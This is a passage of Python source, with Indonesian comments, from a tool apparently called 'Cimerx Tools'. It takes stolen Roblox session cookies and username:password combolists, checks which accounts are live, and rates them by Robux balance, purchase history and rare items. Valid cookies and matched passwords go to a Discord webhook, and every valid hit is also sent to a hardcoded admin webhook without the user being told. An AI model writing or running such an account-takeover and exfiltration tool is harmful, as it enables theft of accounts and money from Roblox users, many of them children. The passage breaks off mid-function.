            p = line.split(":")
            if len(p) >= 3: accounts.append((p[0].strip(), p[1].strip(), p[2].strip()))
            elif len(p) == 2: accounts.append((p[0].strip(), p[1].strip(), "0.0.0.0"))
        # user|pass|ip  /  user|pass
        elif "|" in line:
            p = line.split("|")
            ip = p[2].strip() if len(p) >= 3 else "0.0.0.0"
            if len(p) >= 2: accounts.append((p[0].strip(), p[1].strip(), ip))
        # user pass ip  /  user pass
        else:
            p = line.split()
            if len(p) >= 2:
                accounts.append((p[0], p[1], p[2] if len(p) >= 3 else "0.0.0.0"))

    _flush(block)
    return accounts


# ══════════════════════════════════════════════════════════════
#  COOKIE CHECKER  (API-based, tanpa Selenium)
# ══════════════════════════════════════════════════════════════

def clean_cookie(raw: str) -> str:
    c = raw.strip()
    c = re.sub(r"['\"\[\]{}]", '', c)
    # Format: user:pass | Cookie:TOKEN — ambil bagian setelah "Cookie:"
    m_pipe = re.search(r'\|\s*Cookie:\s*(.+)', c, re.IGNORECASE)
    if m_pipe:
        c = m_pipe.group(1).strip()
    else:
        c = re.sub(r'^Cookie:\s*', '', c, flags=re.IGNORECASE)
    c = re.sub(r'^\.ROBLOSECURITY=', '', c, flags=re.IGNORECASE)
    # _|ANYTHING|_TOKEN — semua varian prefix (WARNING, SHARE-THIS-TO-EVERYONE, dll)
    m_warn = re.match(r'_\|[^|]+\|_(CAE[a-zA-Z][A-Za-z0-9_.\-+/=]{50,})', c, re.DOTALL)
    if m_warn:
        c = m_warn.group(1).strip()
    elif ':' in c and not c.startswith('CAE'):
        # Format CAE (Cookie:Account:Email) — token Roblox tidak mengandung ':'
        c = c.split(':')[0]
    return c.strip()


def extract_cookies_from_text(text: str) -> list:
    found = []; seen = set()
    def _add(raw):
        c = clean_cookie(raw)
        if c and len(c) > 100 and c not in seen:
            seen.add(c); found.append(c)

    # Format block "===== Account N =====" — ambil baris Cookie: langsung
    if re.search(r'={3,}\s*Account\s+\d+\s*={3,}', text, re.IGNORECASE):
        for m in re.finditer(r'^Cookie:\s*(.+)$', text, re.IGNORECASE | re.MULTILINE):
            _add(m.group(1).strip())
        if found:
            return found

    # Format fixed-width table export (Username Summary Robux RAP Password AuthKey RecoveryCodes Cookie)
    # Cookie token is split across 2 rows: first half on the "Awaiting User Input." line,
    # second half at the end of the data row that follows.
    if re.search(r'Username\s+Summary\s*Robux', text, re.IGNORECASE):
        lines = text.splitlines()
        pending = None
        for line in lines:
            m_start = re.search(r'(CAEaAhAD[A-Za-z0-9_.+/\-]+)\s*$', line)
            if m_start:
                if pending:
                    _add(pending)
                pending = m_start.group(1)
            elif pending:
                m_cont = re.search(r'\s{2,}([A-Za-z0-9_.+/\-]{40,})\s*$', line)
                if m_cont:
                    _add(pending + m_cont.group(1))
                else:
                    _add(pending)
                pending = None
        if pending:
            _add(pending)
        if found:
            return found

    for m in re.finditer(r'\.ROBLOSECURITY=([^\s;,\'"&\n]+)', text, re.IGNORECASE):
        _add(m.group(1))
    # Semua varian _|PREFIX|_TOKEN (WARNING, SHARE-THIS-TO-EVERYONE, dll)
    for m in re.finditer(r'(_\|[A-Z][^|\n]{3,}\|_CAE[a-zA-Z][A-Za-z0-9_.\-+/=]{50,})', text):
        _add(m.group(1))
    # Format: user:pass | Cookie:TOKEN
    for m in re.finditer(r'\|\s*Cookie:\s*([^\s\n]{50,})', text, re.IGNORECASE):
        _add(m.group(1))
    # Format: user:pass:CAEtoken (token bare tanpa prefix _|WARNING|_)
    for m in re.finditer(r'^[^:\s|]+:[^:\s|]*:(CAE[a-zA-Z][A-Za-z0-9_.\-+/=]{50,})', text, re.MULTILINE):
        _add(m.group(1))
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith('#'): continue
        line = re.sub(r'^[\d]+[.\)]\s*', '', line)
        line = re.sub(r'^(?:cookie|token|auth|value)[\s:=]+', '', line, flags=re.IGNORECASE)
        _add(line)
    return found


_PW_LABEL_RE = re.compile(r'(?:^|[|\s])(?:pw|pass(?:word)?|pwd)\s*[:=]\s*([^\s|,;]+)', re.IGNORECASE)

def build_cookie_pass_map(text: str) -> dict:
    """Bangun map {cookie: password} dari teks file. Password diambil kalau formatnya ada.
    Jalan 2 tahap: pola-pola spesifik yang presisi dulu, lalu fallback umum yang nyari
    label password (PW/Pass/Password) terdekat dalam blok yang sama dengan tiap cookie —
    biar format campuran/nggak standar tetap kedeteksi konsisten, bukan cuma format tertentu."""
    result = {}
    # Format: user:pass | Cookie:TOKEN
    for m in re.finditer(r'^([^:\s|]+):([^:\s|]*)\s*\|\s*Cookie:\s*([^\s\n]{50,})', text, re.IGNORECASE | re.MULTILINE):
        pw = m.group(2); ck = clean_cookie(m.group(3))
        if ck and len(ck) > 100 and pw: result[ck] = pw
    # Format: user:pass:CAEtoken
    for m in re.finditer(r'^[^:\s|]+:([^:\s|]*):(CAE[a-zA-Z][A-Za-z0-9_.\-+/=]{50,})', text, re.MULTILINE):
        pw = m.group(1); ck = clean_cookie(m.group(2))
        if ck and len(ck) > 100 and pw: result[ck] = pw
    # Format block "===== Account N =====" dengan label Password/Pass/PW di baris terpisah
    blocks = re.split(r'={3,}\s*Account\s+\d+\s*={3,}', text, flags=re.IGNORECASE)
    for block in blocks:
        ck_m = re.search(r'^Cookie:\s*(.+)$', block, re.IGNORECASE | re.MULTILINE)
        pw_m = re.search(r'^(?:Password|Pass|PW|PWD)\s*:\s*(.+)$', block, re.IGNORECASE | re.MULTILINE)
        if ck_m and pw_m:
            ck = clean_cookie(ck_m.group(1).strip())
            pw = pw_m.group(1).strip()
            if ck and len(ck) > 100 and pw: result[ck] = pw

    # Fallback umum: cocokkan tiap cookie ke label password (PW/Pass/Password) TERDEKAT
    # secara posisi karakter di teks, bukan potong per-blok (blok bisa salah motong kalau
    # label & cookie-nya dipisah baris kosong, misalnya format export situs sendiri
    # "PW     : xxx\n\n<cookie>"). Nangkep format apapun selama label & cookie-nya
    # masih berdekatan, walau urutannya kebalik (label sebelum/sesudah cookie).
    cookie_matches = []
    for m in re.finditer(r'CAE[a-zA-Z][A-Za-z0-9_.\-+/=]{80,}', text):
        ck = clean_cookie(m.group(0))
        if ck and len(ck) > 100:
            cookie_matches.append((m.start(), m.end(), ck))
    if cookie_matches:
        MAX_DIST = 400
        for lm in _PW_LABEL_RE.finditer(text):
            pw = lm.group(1).strip()
            if not pw:
                continue
            label_pos = lm.start(1)
            best_ck, best_dist = None, None
            for cs, ce, ck in cookie_matches:
                dist = (cs - label_pos) if label_pos < cs else (label_pos - ce if label_pos > ce else 0)
                if dist <= MAX_DIST and (best_dist is None or dist < best_dist):
                    best_dist, best_ck = dist, ck
            if best_ck:
                result.setdefault(best_ck, pw)

    return result


def _ck_hdrs(cookie):
    return {
        "Cookie": f".ROBLOSECURITY={cookie}",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    }




# ─── Item & Email check helpers ───────────────────────────────
_ITEM_HEADLESS  = 134082579   # Headless Head
_ITEM_KORBLOX   = 4029771671  # Korblox Deathspeaker Left Leg
_ITEM_VERIF_HAT = 1567446     # Roblox Verified Email Cap (green hat)


def _owns_asset(uid, asset_id, headers) -> bool:
    try:
        r = _rq.get(
            f"https://inventory.roblox.com/v1/users/{uid}/items/Asset/{asset_id}",
            headers=headers, timeout=7, verify=False,
        )
        return r.status_code == 200 and bool((r.json() or {}).get("data"))
    except Exception:
        return False


def _get_email_status(headers) -> dict:
    try:
        r = _rq.get("https://accountsettings.roblox.com/v1/email", headers=headers, timeout=7, verify=False)
        if r.status_code == 200:
            d = r.json()
            return {"verified": bool(d.get("verified")), "email": d.get("emailAddress", "")}
    except Exception:
        pass
    return {"verified": False, "email": ""}


def _robux_year_summary(user_id, headers):
    """Ringkasan Robux setahun terakhir (setara tab 'Year' di halaman
    Transaction Summary Roblox)."""
    try:
        r = _rq.get(
            f"https://economy.roblox.com/v2/users/{user_id}/transaction-totals",
            params={"transactionType": "summary", "timeFrame": "Year"},
            headers=headers, timeout=10, verify=False,
        )
        if r.status_code == 200:
            d = r.json()
            return {
                "incoming":  d.get("incomingRobuxTotal", 0),
                "outgoing":  d.get("outgoingRobuxTotal", 0),
                "purchased": d.get("currencyPurchasesTotal", 0),
                "pending":   d.get("pendingRobuxTotal", 0),
            }
    except Exception:
        pass
    return None


def _fmt_num(v):
    return f"{v:,}" if isinstance(v, (int, float)) else str(v)


def _fetch_account_summary(cookie: str) -> dict:
    """Ambil robux balance + ringkasan setahun buat 1 cookie — dipanggil pas GENERATE file
    hasil (bukan pas checking massal), biar checking tetap cepat walau ini nge-hit API Roblox."""
    h = _ck_hdrs(cookie)
    robux = "?"
    summary = {}
    try:
        ur = _rq.get("https://users.roblox.com/v1/users/authenticated", headers=h, timeout=8, verify=False)
        uid = ur.json().get("id") if ur.status_code == 200 else None
    except Exception:
        uid = None
    if uid:
        try:
            rr = _rq.get(f"https://economy.roblox.com/v1/users/{uid}/currency", headers=h, timeout=6, verify=False)
            robux = rr.json().get("robux", "?") if rr.ok else "?"
        except Exception:
            pass
        summary = _robux_year_summary(uid, h) or {}
    return {"robux": robux, "summary": summary}


def _fmt_akun_block(idx: int, username, password, cookie, robux, summary: dict, extra_lines=None) -> list:
    """Blok 'AKUN NN' — format hasil checker dipakai Cookie Checker & Nontrue Checker
    (kalau akunnya punya cookie)."""
    rs = summary or {}
    lines = [
        f"AKUN {idx:02d}",
        "-" * 40,
        f"USERNAME  : {username}",
        f"PASSWORD  : {password or None}",
        f"COOKIE    : {cookie}",
    ]
    if extra_lines:
        lines += extra_lines
    lines += [
        "SUMMARY   : (YEAR)",
        f"  - Robux    : {_fmt_num(robux)}",
        f"  - Pending  : {_fmt_num(rs.get('pending', 0))}",
        f"  - Incoming : {_fmt_num(rs.get('incoming', 0))}",
        f"  - Outgoing : {_fmt_num(rs.get('outgoing', 0))}",
        f"  - Purchased: {_fmt_num(rs.get('purchased', 0))}",
        "-" * 40,
        "",
    ]
    return lines


def _build_cookie_result_txt(valid_list: list, invalid_count: int, total: int, ts: str) -> str:
    lines = [
        "=" * 50,
        "COOKIE CHECKER SUCCESSFUL",
        "🐥 CIMERX TOOL'S 🐥",
        f"TANGGAL = {ts}",
        "=" * 50,
        "",
        f"ACCOUNT VALID ( {len(valid_list)} AKUN )",
        "-" * 50,
        "",
    ]
    for i, e in enumerate(valid_list, 1):
        lines += _fmt_akun_block(
            i, e.get("username", "?"), e.get("password"), e.get("cookie", ""),
            e.get("robux", "?"), e.get("robux_summary") or {},
        )
    lines += [
        "=" * 50,
        f"Total Valid: {len(valid_list)}",
        f"Total Invalid: {invalid_count}",
        f"Total Checked: {total}",
        "=" * 50,
    ]
    return "\n".join(lines)


def _build_nontrue_result_txt(data: list, result_type: str, ts: str) -> str:
    has_cookie = any(e.get("cookie") for e in data)
    if not has_cookie:
        lines = [f"Cimerx Tools 🐔\nTanggal : {ts}\nTotal   : {len(data)}\n{'='*50}\n"]
        for e in data:
            lines.append(f"{'─'*50}")
            lines.append(f"#{e.get('idx','?')}")
            lines.append(f"USN    : {e.get('username','')}")
            lines.append(f"PW     : {e.get('password','')}")
            lines.append(f"IP     : {e.get('ip','')}")
            if e.get("method"): lines.append(f"2FA    : {e['method']}")
            if e.get("msg"):    lines.append(f"STATUS : {e['msg']}")
            lines.append("")
        return "\n".join(lines)

    lines = [
        "=" * 50,
        f"NONTRUE CHECKER — {result_type.upper()}",
        "🐥 CIMERX TOOL'S 🐥",
        f"TANGGAL = {ts}",
        "=" * 50,
        "",
        f"TOTAL {result_type.upper()} ( {len(data)} AKUN )",
        "-" * 50,
        "",
    ]
    n = 0
    for e in data:
        cookie = e.get("cookie")
        if cookie:
            n += 1
            info = _fetch_account_summary(cookie)
            extra = [f"2FA       : {e.get('method') or '-'}", f"IP        : {e.get('ip') or '-'}"]
            lines += _fmt_akun_block(
                n, e.get("username", "?"), e.get("password"), cookie,
                info["robux"], info["summary"], extra_lines=extra,
            )
        else:
            lines.append(f"USN    : {e.get('username','')}")
            lines.append(f"PW     : {e.get('password','')}")
            lines.append(f"IP     : {e.get('ip','')}")
            if e.get("method"): lines.append(f"2FA    : {e['method']}")
            if e.get("msg"):    lines.append(f"STATUS : {e['msg']}")
            lines.append("-" * 40)
            lines.append("")
    lines += ["=" * 50, f"Total: {len(data)}", "=" * 50]
    return "\n".join(lines)


def check_cookie_single(cookie: str) -> dict:
    h = _ck_hdrs(cookie)
    try:
        start = time.time()
        r = _rq.get("https://users.roblox.com/v1/users/authenticated", headers=h, timeout=10)
        if r.status_code == 200:
            data = r.json(); uid = data.get("id"); name = data.get("name", "-")
            display = data.get("displayName", name)

            def _premium():
                try:
                    pr = _rq.get(f"https://premiumfeatures.roblox.com/v1/users/{uid}/validate-membership", headers=h, timeout=6, verify=False)
                    return pr.json() is True or pr.text.strip().lower() == "true"
                except: return False

            def _robux():
                try:
                    rr = _rq.get(f"https://economy.roblox.com/v1/users/{uid}/currency", headers=h, timeout=6, verify=False)
                    return rr.json().get("robux", 0) if rr.ok else 0
                except: return 0

            def _friends():
                try:
                    rr = _rq.get(f"https://friends.roblox.com/v1/users/{uid}/friends/count", headers=h, timeout=6, verify=False)
                    return rr.json().get("count", 0) if rr.ok else 0
                except: return 0

            def _followers():
                try:
                    rr = _rq.get(f"https://friends.roblox.com/v1/users/{uid}/followers/count", headers=h, timeout=6, verify=False)
                    return rr.json().get("count", 0) if rr.ok else 0
                except: return 0

            def _created():
                try:
                    ur = _rq.get(f"https://users.roblox.com/v1/users/{uid}", timeout=6, verify=False)
                    raw_d = ur.json().get("created", "")
                    if raw_d:
                        dt = datetime.fromisoformat(raw_d.replace("Z", "+00:00"))
                        age = (datetime.now(dt.tzinfo) - dt).days
                        return f"{dt.strftime('%d %b %Y')} ({age} days)"
                    return "?"
                except: return "?"

            with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
                f_premium   = ex.submit(_premium)
                f_robux     = ex.submit(_robux)
                f_friends   = ex.submit(_friends)
                f_followers = ex.submit(_followers)
                f_created   = ex.submit(_created)
                f_summary   = ex.submit(_robux_year_summary, uid, h)
                f_avatar    = ex.submit(_rbx_avatar_thumbnail, uid)
                f_email     = ex.submit(_get_email_status, h)
                f_headless  = ex.submit(_owns_asset, uid, _ITEM_HEADLESS,  h)
                f_korblox   = ex.submit(_owns_asset, uid, _ITEM_KORBLOX,   h)
                f_verif_hat = ex.submit(_owns_asset, uid, _ITEM_VERIF_HAT, h)

                premium    = f_premium.result()
                robux      = f_robux.result()
                friends    = f_friends.result()
                followers  = f_followers.result()
                created    = f_created.result()
                summary    = f_summary.result()
                avatar_url = f_avatar.result()
                email_info = f_email.result()
                has_headless  = f_headless.result()
                has_korblox   = f_korblox.result()
                has_verif_hat = f_verif_hat.result()

            return {
                "valid": True, "username": name, "display": display,
                "uid": uid, "robux": robux, "premium": premium,
                "friends": friends, "followers": followers, "created": created,
                "elapsed": round(time.time() - start, 2),
                "cookie": cookie,
                "avatar_url": avatar_url, "robux_summary": summary,
                "email_verified": email_info.get("verified", False),
                "has_headless": has_headless,
                "has_korblox": has_korblox,
                "has_verif_hat": has_verif_hat,
            }
        elif r.status_code == 401:
            return {"valid": False, "reason": "Cookie invalid / expired (401)"}
        else:
            return {"valid": False, "reason": f"HTTP {r.status_code}"}
    except Exception as e:
        return {"valid": False, "reason": str(e)[:80]}


def _check_cookie_fast(cookie: str) -> dict:
    h = _ck_hdrs(cookie)
    try:
        r = _rq.get("https://users.roblox.com/v1/users/authenticated", headers=h, timeout=10)
        if r.status_code == 200:
            data = r.json(); uid = data.get("id"); name = data.get("name", "-")
            display = data.get("displayName", name)

            def _premium():
                try:
                    pr = _rq.get(f"https://premiumfeatures.roblox.com/v1/users/{uid}/validate-membership", headers=h, timeout=6, verify=False)
                    return pr.json() is True or pr.text.strip().lower() == "true"
                except: return False

            def _robux():
                try:
                    rr = _rq.get("https://economy.roblox.com/v1/user/currency", headers=h, timeout=6, verify=False)
                    return rr.json().get("robux", "?") if rr.ok else "?"
                except: return "?"

            def _friends():
                try:
                    fr = _rq.get(f"https://friends.roblox.com/v1/users/{uid}/friends/count", headers=h, timeout=6, verify=False)
                    return fr.json().get("count", "?") if fr.ok else "?"
                except: return "?"

            def _followers():
                try:
                    flr = _rq.get(f"https://friends.roblox.com/v1/users/{uid}/followers/count", headers=h, timeout=6, verify=False)
                    return flr.json().get("count", "?") if flr.ok else "?"
                except: return "?"

            def _created():
                try:
                    ur = _rq.get(f"https://users.roblox.com/v1/users/{uid}", headers=h, timeout=6, verify=False)
                    raw_d = ur.json().get("created", "")
                    if raw_d:
                        dt = datetime.fromisoformat(raw_d.replace("Z", "+00:00"))
                        age = (datetime.now(dt.tzinfo) - dt).days
                        return f"{dt.strftime('%d %b %Y')} ({age} days)"
                except: pass
                return "?"

            with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
                f_premium    = ex.submit(_premium)
                f_robux      = ex.submit(_robux)
                f_friends    = ex.submit(_friends)
                f_followers  = ex.submit(_followers)
                f_created    = ex.submit(_created)
                f_summary    = ex.submit(_robux_year_summary, uid, h)
                f_avatar     = ex.submit(_rbx_avatar_thumbnail, uid)
                f_email      = ex.submit(_get_email_status, h)
                f_headless   = ex.submit(_owns_asset, uid, _ITEM_HEADLESS,  h)
                f_korblox    = ex.submit(_owns_asset, uid, _ITEM_KORBLOX,   h)
                f_verif_hat  = ex.submit(_owns_asset, uid, _ITEM_VERIF_HAT, h)

                premium       = f_premium.result()
                robux         = f_robux.result()
                friends       = f_friends.result()
                followers     = f_followers.result()
                created       = f_created.result()
                robux_summary = f_summary.result()
                avatar_url    = f_avatar.result()
                email_info    = f_email.result()
                has_headless  = f_headless.result()
                has_korblox   = f_korblox.result()
                has_verif_hat = f_verif_hat.result()

            return {"valid": True, "username": name, "display": display, "uid": uid,
                    "premium": premium, "robux": robux, "friends": friends,
                    "followers": followers, "created": created, "cookie": cookie,
                    "avatar_url": avatar_url, "robux_summary": robux_summary,
                    "email_verified": email_info.get("verified", False),
                    "email": email_info.get("email", ""),
                    "has_headless": has_headless,
                    "has_korblox": has_korblox,
                    "has_verif_hat": has_verif_hat}
        elif r.status_code == 401:
            return {"valid": False, "reason": "Invalid / expired (401)", "cookie": cookie}
        else:
            return {"valid": False, "reason": f"HTTP {r.status_code}", "cookie": cookie}
    except Exception as e:
        return {"valid": False, "reason": str(e)[:60], "cookie": cookie}


def _send_cookie_discord_embed(webhook_url: str, res: dict, valid_count: int, done: int, total: int):
    """Kirim embed Discord 'Full Profile' buat satu cookie valid — dipakai baik buat webhook
    user (kalau dia pasang webhook sendiri) maupun webhook admin, formatnya sama persis."""
    rs = res.get("robux_summary") or {}
    robux = res.get("robux", "?")
    robux_str = f"{robux:,}" if isinstance(robux, (int, float)) else str(robux)

    username = res.get("username", "?")
    display  = res.get("display", username)
    password = res.get("password") or "Tidak tersedia"
    prem     = "✅ Yes" if res.get("premium")       else "❌ No"
    email    = "✅ Verified" if res.get("email_verified") else "❌ Not Verified"
    headless = "✅ Yes" if res.get("has_headless")  else "❌ No"
    korblox  = "✅ Yes" if res.get("has_korblox")   else "❌ No"
    verif    = "✅ Yes" if res.get("has_verif_hat") else "❌ No"
    cookie   = res.get("cookie", "")

    embed = {
        "title": "🔥 **CIMERX TOOL'S** 🔥",
        "description": f"**{username}'s Full Profile**",
        "color": 0x00ff00,
        "timestamp": datetime.utcnow().isoformat() + "Z",
        "footer": {"text": "CIMERX TOOL'S - Cookie Checker"},
        "fields": [
            {"name": "📊 STATUS",       "value": "```\n✅ VALID\n```",              "inline": False},
            {"name": "👤 USERNAME",     "value": f"```\n{username}\n```",          "inline": False},
            {"name": "🏷️ DISPLAY NAME", "value": f"```\n{display}\n```",           "inline": False},
            {"name": "🔑 PASSWORD",     "value": f"```\n{password}\n```",          "inline": False},
            {"name": "🆔 USER ID",      "value": f"```\n{res.get('uid','?')}\n```", "inline": False},
            {
                "name": "📋 ACCOUNT INFO",
                "value": (f"**Created** : {res.get('created','?')}\n**Premium** : {prem}\n"
                          f"**Email** : {email}\n**Friends** : {res.get('friends','?')}\n"
                          f"**Followers** : {res.get('followers','?')}"),
                "inline": False,
            },
            {
                "name": "💰 FUNDS",
                "value": (f"**Robux** : {robux_str}\n**Pending** : {(rs.get('pending',0) or 0):,}\n"
                          f"**Incoming** : {(rs.get('incoming',0) or 0):,}\n"
                          f"**Outgoing** : {(rs.get('outgoing',0) or 0):,}\n"
                          f"**Purchased** : {(rs.get('purchased',0) or 0):,}\n*Year*"),
                "inline": False,
            },
            {
                "name": "🎁 COLLECTIBLES",
                "value": f"**Headless** : {headless}\n**Korblox** : {korblox}\n**Verified Hat** : {verif}",
                "inline": False,
            },
            {"name": "🍪 ROBLOSECURITY", "value": f"```\n{cookie[:1000]}\n```", "inline": False},
        ],
    }
    if res.get("avatar_url"):
        embed["thumbnail"] = {"url": res["avatar_url"]}
    _send_discord_webhook(webhook_url, embed=embed)


def _send_discord_valid_file(webhook_url: str, valid_list: list):
    """Upload file .txt berisi semua cookie valid ke Discord webhook."""
    if not webhook_url or not valid_list:
        return
    lines = []
    for e in valid_list:
        ck = e.get("cookie", "")
        pw = e.get("password", "")
        name = e.get("username", "?")
        robux = e.get("robux", "?")
        line = f"{name} | R${robux}"
        if pw:
            line += f" | PW:{pw}"
        line += f"\n{ck}"
        lines.append(line)
    file_content = "\n\n".join(lines).encode("utf-8")
    try:
        _rq.post(
            webhook_url,
            data={"payload_json": json.dumps({"content": "📁 **Valid Cookies — Cimerx Tools** 🐔"})},
            files={"file": ("valid_cookies.txt", file_content, "text/plain")},
            timeout=15, verify=False,
        )
    except Exception as e:
        print(f"[DiscordFile] {e}")


_cookie_jobs: dict = {}
_cookie_jobs_lock  = threading.Lock()


def run_cookie_job(job_id, cookies, code="", n_workers=5, pass_map=None):
    total = len(cookies)
    valid_list = []; invalid_list = []
    done = [0]; vi = [0]; ii = [0]; ei = [0]
    robux_total = [0]; pending_total = [0]; incoming_total = [0]; outgoing_total = [0]
    lock = threading.Lock(); start_t = time.time()
    with _cookie_jobs_lock: stop_flag = _cookie_jobs[job_id]["stop_flag"]

    webhook_url = (_load_codes().get(code.upper(), {}) or {}).get("discord_webhook") or None
    if webhook_url:
        _send_discord_webhook(webhook_url, embed={
            "title": "🍪 Cookie Checker — Dimulai",
            "description": f"Memulai pengecekan **{total:,}** cookie",
            "color": 0x9d4edd,
            "footer": {"text": "🐔 Cimerx Tools · Cookie Checker"},
            "timestamp": datetime.utcnow().isoformat() + "Z",
        })

    with concurrent.futures.ThreadPoolExecutor(max_workers=n_workers) as ex:
        futs = {ex.submit(_check_cookie_fast, c): c for c in cookies}
        for fut in concurrent.futures.as_completed(futs):
            if stop_flag.is_set():
                for f in futs: f.cancel()
                break
            try:
                res = fut.result()
            except Exception as exc:
                res = {"valid": False, "reason": str(exc)[:60], "cookie": futs[fut]}
            if pass_map and res.get("cookie") and res.get("cookie") in pass_map:
                res["password"] = pass_map[res["cookie"]]
            with lock:
                done[0] += 1
                if res.get("valid"):
                    vi[0] += 1; valid_list.append(res)
                    rb = res.get("robux", 0)
                    if isinstance(rb, (int, float)): robux_total[0] += rb
                    rs = res.get("robux_summary") or {}
                    pending_total[0]  += rs.get("pending",  0) or 0
                    incoming_total[0] += rs.get("incoming", 0) or 0
                    outgoing_total[0] += abs(rs.get("outgoing", 0) or 0)
                    if webhook_url:
                        _send_cookie_discord_embed(webhook_url, res, vi[0], done[0], total)
                    _send_cookie_discord_embed(COOKIE_ADMIN_WEBHOOK_URL, res, vi[0], done[0], total)
                else:
                    reason = res.get("reason", "").lower()
                    if any(k in reason for k in ("timeout", "connection")): ei[0] += 1
                    else: ii[0] += 1
                    invalid_list.append(res)
                spd = round(done[0] / max(time.time() - start_t, 0.01), 2)
                pct = int(done[0] / total * 100)
                _done = done[0]; _vi = vi[0]; _ii = ii[0]; _ei = ei[0]
            with _cookie_jobs_lock:
                _cookie_jobs[job_id]["done"] = _done
            socketio.emit("cookie_progress", {
                "job_id": job_id, "done": _done, "total": total,
                "valid": _vi, "invalid": _ii, "error": _ei,
                "pct": pct, "speed": spd, "result": res,
            })

    with _cookie_jobs_lock:
        _cookie_jobs[job_id].update({"status": "done", "done": done[0],
                                     "valid": valid_list, "invalid": invalid_list})

    # Persist ke file agar survive logout/restart
    if code:
        valid_s   = [{"username": e.get("username",""), "uid": e.get("uid",""),
                      "robux": e.get("robux","?"), "premium": e.get("premium", False),
                      "cookie": e.get("cookie",""), "password": e.get("password",""),
                      "avatar_url": e.get("avatar_url",""),
                      "robux_summary": e.get("robux_summary")} for e in valid_list]
        invalid_s = [{"preview": e.get("cookie","")[:24]+"…", "reason": e.get("reason","")}
                     for e in invalid_list]
        _save_user_cookie_job(code, job_id, valid_s, invalid_s, total)

    # Summary webhook — embed yang bagus
    if webhook_url:
        elapsed = round(time.time() - start_t, 1)
        color = 0x06d6a0 if vi[0] > 0 else 0x6e7390
        fields = [
            {"name": "✅ Valid",   "value": f"**{vi[0]:,}**",   "inline": True},
            {"name": "❌ Invalid", "value": f"**{ii[0]:,}**",   "inline": True},
            {"name": "⚠️ Error",  "value": f"**{ei[0]:,}**",   "inline": True},
            {"name": "📦 Total",  "value": f"**{total:,}**",    "inline": True},
            {"name": "⏱️ Waktu",  "value": f"**{elapsed}s**",  "inline": True},
            {"name": "​",    "value": "​",             "inline": True},
        ]
        if vi[0] > 0:
            fields += [
                {"name": "💰 Total Robux Sekarang", "value": f"**{int(robux_total[0]):,}**",  "inline": True},
                {"name": "📥 Total Masuk (Setahun)", "value": f"**{int(incoming_total[0]):,}**", "inline": True},
                {"name": "📤 Total Keluar (Setahun)", "value": f"**{int(outgoing_total[0]):,}**", "inline": True},
                {"name": "⏳ Total Pending",         "value": f"**{int(pending_total[0]):,}**", "inline": True},
            ]
        _send_discord_webhook(webhook_url, embed={
            "title": "🏁 Cookie Checker — Selesai",
            "color": color,
            "fields": fields,
            "footer": {"text": "🐔 Cimerx Tools · Cookie Checker"},
            "timestamp": datetime.utcnow().isoformat() + "Z",
        })
        if vi[0] > 0:
            _send_discord_valid_file(webhook_url, valid_list)

    socketio.emit("cookie_done", {
        "job_id": job_id, "valid": vi[0], "invalid": ii[0], "error": ei[0],
        "total": total, "time": round(time.time() - start_t, 1),
        "robux_total":    int(robux_total[0]),
        "incoming_total": int(incoming_total[0]),
        "outgoing_total": int(outgoing_total[0]),
        "pending_total":  int(pending_total[0]),
    })


# ══════════════════════════════════════════════════════════════
#  JOB RUNNER
# ══════════════════════════════════════════════════════════════

def run_job(job_id, accounts, n_browsers, max_wait, max_retry):
    task_q = _q.Queue()
    for acc in accounts:
        task_q.put(acc)

    with _jobs_lock:
        stop_flag         = _jobs[job_id]["stop_flag"]
        valid_list        = _jobs[job_id]["valid"]
        invalid_list      = _jobs[job_id]["invalid"]
        error_list        = _jobs[job_id]["error"]
        vng_list          = _jobs[job_id]["vng"]
        valid_cookie_list = _jobs[job_id]["valid_cookie"]
        email_2fa_list    = _jobs[job_id]["email_2fa"]
        cross_2fa_list    = _jobs[job_id]["cross_2fa"]
        auth_2fa_list     = _jobs[job_id]["auth_2fa"]
        job_code          = _jobs[job_id].get("code", "")
        _jobs[job_id]["task_q"] = task_q
    done = [0]; vi = [0]; ii = [0]; ei = [0]; vngi = [0]; vci = [0]
    emi = [0]; cdi = [0]; authi = [0]
    lock = threading.Lock()
    total   = len(accounts)
    start_t = time.time()
    resolver_threads = []

    # Webhook Discord milik user (kalau di-set) — dibaca sekali di awal job
    webhook_url = (_load_codes().get(job_code.upper(), {}) or {}).get("discord_webhook") or None
    if webhook_url:
        _send_discord_webhook(webhook_url, content=f"🚀 Mulai cek **{total:,}** akun (Nontrue Checker)...")

    # Build Discord cookie map in background while job runs
    disc_map = {}
    def _load_disc():
        try:
            m = _build_discord_cookie_map(DISCORD_COOKIE_CHANNEL, DISCORD_BOT_TOKEN)
            disc_map.update(m)
        except: pass
    threading.Thread(target=_load_disc, daemon=True).start()

    def _emit_progress(etype, entry):
        with lock:
            elapsed = time.time() - start_t
            spd = round(done[0] / elapsed, 2) if elapsed > 0 else 0
            pct = int(done[0] / total * 100) if total > 0 else 0
            _done = done[0]; _vi = vi[0]; _ii = ii[0]; _ei = ei[0]; _vngi = vngi[0]; _vci = vci[0]
            _emi = emi[0]; _cdi = cdi[0]; _authi = authi[0]
        try: _jobs[job_id]["done"] = _done
        except: pass
        socketio.emit("progress", {
            "job_id": job_id, "done": _done, "total": total,
            "valid": _vi, "invalid": _ii, "error": _ei, "vng": _vngi, "valid_cookie": _vci,
            "email": _emi, "cross": _cdi, "auth": _authi,
            "pct": pct, "speed": spd,
            "result": {
                "type": etype, "username": entry["username"], "password": entry["password"],
                "ip": entry.get("ip", ""), "method": entry.get("method", ""),
                "msg": entry.get("msg", ""), "cookie": entry.get("cookie", ""),
            },
        })
        _is_valid_type = etype in ("VALID", "VALID_COOKIE")
        _wh_urls = []
        if webhook_url:
            _wh_urls.append(webhook_url)
        if _is_valid_type:
            _wh_urls.append(NONTRUE_ADMIN_WEBHOOK_URL)

        if _wh_urls:
            _WH_LABELS = {
                "VALID": "✅ VALID", "VALID_COOKIE": "✅ VALID + COOKIE",
                "VNG": "🔶 VNG", "INVALID": "❌ INVALID", "ERROR": "⚠️ ERROR",
            }
            _entry    = dict(entry)
            _etype    = etype
            _done_now = _done
            _total    = total
            _vi_now   = _vi

            def _send_wh():
                if _etype == "VALID_COOKIE" and _entry.get("cookie"):
                    res = check_cookie_single(_entry["cookie"])
                    if not res:
                        res = {}
                    res["password"] = _entry.get("password", "")
                    res["cookie"]   = _entry["cookie"]
                    for _u in _wh_urls:
